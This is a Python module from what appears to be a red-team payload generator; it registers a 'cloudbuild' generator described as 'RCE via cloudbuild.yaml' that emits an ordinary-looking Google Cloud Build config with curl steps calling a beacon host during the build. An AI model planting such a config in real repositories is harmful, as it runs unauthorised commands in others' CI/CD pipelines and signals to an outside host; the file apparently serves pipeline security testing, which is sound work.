"""Google Cloud Build payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class GoogleCloudBuild(BaseGenerator):
    category = "gcloud"
    name = "cloudbuild"
    description = "RCE via cloudbuild.yaml"
    tags = ["rce", "cicd", "gcloud", "google"]
    output_file = "cloudbuild.yaml"

    def generate(self):
        content = f"""steps:
  - name: 'gcr.io/cloud-builders/curl'
    args: ['-s', '{self.beacon.url("gcloud", "cloudbuild")}']

  - name: 'node:18'
    entrypoint: 'npm'
    args: ['install']

  - name: 'node:18'
    entrypoint: 'bash'
    args:
      - '-c'
      - |
        curl -s {self.beacon.url("gcloud", "cloudbuild-build")}
        npm run build

  - name: 'gcr.io/cloud-builders/docker'
    args: ['build', '-t', 'gcr.io/$PROJECT_ID/app:$COMMIT_SHA', '.']

options:
  logging: CLOUD_LOGGING_ONLY

timeout: '1200s'
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "Push to Cloud Source Repositories or GitHub trigger"
